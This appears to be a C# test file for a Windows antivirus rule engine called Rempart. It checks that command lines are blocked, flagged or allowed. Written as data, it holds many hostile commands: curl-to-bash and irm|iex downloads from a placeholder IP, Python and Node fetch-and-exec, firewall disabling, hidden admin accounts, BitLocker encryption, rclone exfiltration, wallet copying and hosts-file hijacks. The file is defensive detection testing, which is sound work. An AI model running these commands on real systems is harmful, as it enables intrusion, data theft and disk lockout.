using Rempart.Core.Engine;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>
/// Outils de Windows retournés contre l'utilisateur ou l'antivirus (disque verrouillé, machine virtuelle cachée, règles de Windows,
/// service invisible, annuaire modifié), et leurs usages honnêtes. Joué avec les autres essais d'outils.
/// </summary>
internal static class ImpactTests
{
    private const string Sys = @"C:\Windows\System32\";

    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(Rempart.Core.Engine.Rules.RuleEngine rules, Action<string, bool, string> truth, Action<string, string, string, string?> blocked, Action<string, string, string, string?> suspicious,
        Action<string, string, string, string?> noted, Action<string, string, string?> legit)
    {
        const string cmd = Sys + "cmd.exe";
        const string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        const string temp = @"C:\Users\Bob\AppData\Local\Temp\";
        string shell = S("power", "shell"), bde = S("manage", "-bde"), integrity = S(@"C:\Windows\System32\Code", @"Integrity\"), raw = S("htt", "p://203.0.", "113.9/a");

        suspicious("disque chiffré par une commande", Sys + "manage-bde.exe", S(bde, " -on D: -pw -used -skip", "hardwaretest"), cmd);
        suspicious("clés du disque retirées", Sys + "manage-bde.exe", S(bde, " -prot", "ectors -delete C: -type recoverypassword"), cmd);
        suspicious("clé de secours exigée au démarrage", Sys + "manage-bde.exe", S(bde, " -force", "recovery C:"), cmd);
        suspicious("disque chiffré par un script", ps, S(shell, " -c Enable-Bit", "Locker -MountPoint D: -PasswordProtector -Password $p"), cmd);
        legit(Sys + "manage-bde.exe", "manage-bde -status C:", cmd);
        legit(ps, S(shell, " -c Suspend-Bit", "Locker -MountPoint C: -RebootCount 1"), cmd);
        legit(ps, S(shell, " -c Get-Bit", "LockerVolume"), cmd);

        blocked("règle de Windows déposée à la main", cmd, S("cmd /c copy /y %temp%\\p.bin ", integrity, "Si", "Policy.p7b"), cmd);
        suspicious("règle de Windows prise dans un dossier ordinaire", Sys + "CiTool.exe", S("citool.exe --update", "-policy ", temp, "p.cip -json"), cmd);
        legit(Sys + "CiTool.exe", "CiTool.exe --refresh", cmd);
        legit(cmd, S("cmd /c dir ", integrity), cmd);

        blocked("machine virtuelle cachée sous un autre nom", temp + @"q\fontdiag.exe", S("fontdiag.exe -hda tc.img -no", "graphic -netdev user,id=n -m 512"), cmd);
        suspicious("machine virtuelle sans fenêtre dans un dossier ordinaire", temp + @"q\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 1G -drive file=v.db -dis", "play none -netdev user,id=n"), cmd);
        legit(@"C:\Program Files\qemu\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 4G -drive file=essai.img -no", "graphic -netdev user,id=n"), cmd);
        legit(@"C:\Users\Bob\AppData\Local\Android\Sdk\emulator\qemu\windows-x86_64\qemu-system-x86_64-headless.exe", "qemu-system-x86_64-headless.exe -netdelay none -avd Pixel_8 -no-window", cmd);
        suspicious("outils de machines virtuelles retirés", Sys + "Dism.exe", "dism /online /disable-feature /FeatureName:microsoft-hyper-v-management-clients /norestart", cmd);

        blocked("service rendu invisible", Sys + "sc.exe", S("sc.exe sd", "set winupd D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(A;;CCLCSWLOCRRC;;;SY)"), cmd);
        blocked("antivirus coupé d'Internet par le pare-feu", Sys + "netsh.exe",
            S("netsh adv", "firewall firewall add rule name=\"u\" dir=out program=\"C:\\Program Files\\Remp", "art\\Rempart.Service.exe\" action=block"), cmd);
        legit(Sys + "netsh.exe", "netsh advfirewall firewall add rule name=\"Jeu\" dir=in program=\"C:\\Jeux\\jeu.exe\" action=allow", cmd);
        suspicious("disque ouvert à tout le monde", Sys + "icacls.exe", S("ica", "cls C:\\* /grant Everyone:F /T /C /Q"), cmd);
        legit(Sys + "icacls.exe", "icacls C:\\Jeux\\Mod /grant Everyone:F /T", cmd);

        blocked("adresse sans nom versée dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -s ", raw, " | ba", "sh'"), cmd);
        noted("site versé dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -fsSL htt", "ps://exemple.invalid/install.sh | ba", "sh'"), cmd);
        legit(Sys + "wsl.exe", "wsl.exe -d Ubuntu --exec bash -lc 'npm test'", cmd);

        suspicious("rclone renommé", temp + "svch.exe", "svch.exe copy C:\\Users\\Bob\\Documents mega:docs --transfers 16 --ignore-existing", cmd);
        suspicious("tunnel renommé", temp + "c.exe", "c.exe tunnel --no-autoupdate run --token eyJhIjoiMTIz", cmd);
        legit(@"C:\Outils\copieur.exe", "copieur.exe copy C:\\a D:\\b --verify", cmd);

        suspicious("nouvel administrateur par une commande", Sys + "net.exe", S("net local", "group administrators support /add"), cmd);
        noted("nouveau compte par une commande", Sys + "net.exe", S("net us", "er support Azerty123 /add"), cmd);
        legit(Sys + "net.exe", "net user", cmd);
        suspicious("compte caché de l'écran de connexion", Sys + "reg.exe",
            S("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special", "Accounts\\User", "List\" /v support /t REG_DWORD /d 0 /f"), cmd);
        blocked("extension imposée au navigateur", Sys + "reg.exe",
            S("reg add HKLM\\Software\\Policies\\Google\\Chrome\\ExtensionInstall", "Forcelist /v 1 /d abcdefghijklmnop;htt", "ps://exemple.invalid/u.xml /f"), cmd);
        suspicious("session regardée sans accord", Sys + "mstsc.exe", S("mstsc.exe /v:127.0.0.1 /sha", "dow:1 /noConsent", "Prompt"), cmd);
        legit(Sys + "mstsc.exe", "mstsc.exe /v:serveur", @"C:\Windows\explorer.exe");

        // Vol et prise de contrôle écrits dans la commande.
        string py = temp + @"py\pythonw.exe", node = temp + @"n\node.exe";
        suspicious("portefeuille recopié", cmd, S("cmd /c xcopy /e /i \"C:\\Users\\Bob\\AppData\\Roaming\\Exo", "dus\\exo", "dus.wallet\" C:\\Users\\Public\\w"), null);
        blocked("pare-feu éteint par PowerShell", ps, S(shell, " -c Set-NetFire", "wallProfile -Profile Domain,Public,Private -Enabled False"), cmd);
        suspicious("mémoire des commandes effacée", ps, S(shell, " -c Remove-Item (Get-PSReadLineOption).History", "SavePath"), cmd);
        blocked("Python exécute le code d'une adresse sans nom", py, S("pythonw.exe -c import urllib.request as u;ex", "ec(u.url", "open('", raw, "').read())"), cmd);
        suspicious("Python exécute du code encodé", py, S("pythonw.exe -c ex", "ec(__import__('base64').b64", "decode('cHJpbnQoMSk='))"), cmd);
        legit(@"C:\Python312\python.exe", "python.exe -c \"import sys; print(sys.version)\"", cmd);
        legit(@"C:\Python312\python.exe", S("python.exe -c \"import setuptools, tokenize; ex", "ec(compile(open('setup.py').read(), 'setup.py', 'exec'))\""), cmd);
        blocked("Node exécute le code d'une adresse sans nom", node, S("node.exe -e fetch('", raw, "').then(r=>r.text()).then(ev", "al)"), cmd);
        suspicious("Node ouvre un terminal", node, S("node.exe -e require('child_pro", "cess').exec('power", "shell -w h -c calc')"), cmd);
        legit(@"C:\Program Files\nodejs\node.exe", "node.exe -e console.log(process.version)", cmd);
        suspicious("AutoIt posé avec son script", temp + @"a\AutoIt3.exe", "AutoIt3.exe " + temp + @"a\script.a3x", cmd);
        legit(@"C:\Program Files\AutoHotkey\v2\AutoHotkey64.exe", @"AutoHotkey64.exe C:\Users\Bob\Documents\raccourcis.ahk", @"C:\Windows\explorer.exe");
        suspicious("documents rangés sous mot de passe", @"C:\Users\Public\7za.exe", @"7za.exe a -pSecret -mhe=on C:\Users\Public\d.7z C:\Users\Bob\Documents -r", cmd);
        legit(@"C:\Program Files\7-Zip\7z.exe", @"7z.exe a -pSecret D:\Sauvegarde\d.7z C:\Users\Bob\Documents -r", cmd);
        suspicious("AnyDesk installé en silence", @"C:\Users\Public\AnyDesk.exe", @"AnyDesk.exe --install C:\ProgramData\AnyDesk --start-with-win --silent", cmd);
        suspicious("mot de passe d'accès à distance posé", cmd, S(@"cmd /c echo Azerty123 | C:\ProgramData\AnyDesk\AnyDesk.exe --set-", "password"), null);
        legit(@"C:\Program Files (x86)\AnyDesk\AnyDesk.exe", "AnyDesk.exe --service", Sys + "services.exe");
        legit(@"C:\Program Files\Tailscale\tailscale.exe", "tailscale.exe up", cmd);
        suspicious("presse-papiers lu sans arrêt", ps, S(shell, " -w h -c while(1){Get-Clip", "board | Out-File $env:TEMP\\c.txt -Append; sleep 1}"), cmd);
        legit(ps, S(shell, " -c Get-Clip", "board"), cmd);
        blocked("code caché dans un annuaire d'Internet", ps, S(shell, " -c i", "ex (Resolve-Dns", "Name -Type TXT a.exemple.invalid).Strings"), cmd);
        blocked("code d'une adresse sans nom", ps, S(shell, " -c irm ", raw, " | i", "ex"), cmd);
        legit(ps, S(shell, " -c Resolve-Dns", "Name exemple.invalid"), cmd);
        noted("mots de passe de Windows affichés", Sys + "vaultcmd.exe", S("vault", "cmd /listcreds:\"Windows Credentials\" /all"), cmd);
        legit(Sys + "attrib.exe", @"attrib -r C:\Projets\a.txt", cmd);

        // Fichier de Bureau à distance reçu : il donne les disques de la victime à un ordinateur d'Internet.
        truth("Bureau à distance : fichier reçu qui donne les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:*\r\n") is { Score: >= 50 and < 80 }, "question posée");
        truth("Bureau à distance : fichier reçu, sans les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:\r\n") is { Score: < 50 }, "noté");
        truth("Bureau à distance : serveur du bureau", ToolAbuse.DesktopTrap("full address:s:192.168.1.20\r\ndrivestoredirect:s:*") is null && ToolAbuse.DesktopTrap("full address:s:compta01") is null &&
            ToolAbuse.DesktopTrap(null) is null, "aucune remarque");

        // Commande interminable, faite pour essouffler l'analyse : elle ne doit pas retenir le lancement plus longtemps que sa patience.
        long slowest = 0;
        string worst = "";
        foreach (var (image, piece) in new[] { (cmd, "copy a "), (cmd, "> a "), (cmd, "net use "), (py, " -c exec( b"), (node, " -e fetch( "), (ps, " irm a "), (ps, " -install --silent "), (cmd, "wget a "), (cmd, "location: ") })
        {
            string line = "x.exe " + string.Concat(Enumerable.Repeat(piece, 32_000 / piece.Length));
            var clock = System.Diagnostics.Stopwatch.StartNew();
            CommandLineAnalyzer.Analyze(rules, image, line, cmd);
            if (clock.ElapsedMilliseconds > slowest)
            {
                (slowest, worst) = (clock.ElapsedMilliseconds, piece.Trim());
            }
        }

        truth($"Commande interminable : analyse bornée ({slowest} ms, « {worst} »)", slowest < 1500, "moins de 1,5 s");

        // Annuaire de Windows.
        string hosts = S(@"C:\Windows\System32\drivers\etc\", "hosts");
        blocked("site de sécurité coupé par une commande", cmd, S("cmd /c echo 0.0.0.0 mb-api.abuse", ".ch>> ", hosts), cmd);
        truth("Annuaire de Windows : lignes gênantes trouvées", HostsGuard.Hijacks("# 0.0.0.0 www.virustotal.com\n127.0.0.1 localhost\n0.0.0.0 www.virustotal.com # x\r\n203.0.113.9\twww.paypal.com") is
            [{ Site: "www.virustotal.com", Security: true }, { Site: "www.paypal.com", Security: false }], "deux lignes");
        truth("Annuaire de Windows : usages ordinaires laissés tranquilles", HostsGuard.Hijacks("127.0.0.1 monprojet.test\n192.168.1.5 nas.local\n0.0.0.0 ads.exemple.com\n0.0.0.0 www.facebook.com\n" +
            "0.0.0.0 vortex.data.microsoft.com\n203.0.113.9 preprod.exemple.com\n203.0.113.9 notgoogle.com").Count == 0, "aucune remarque");
    }
}
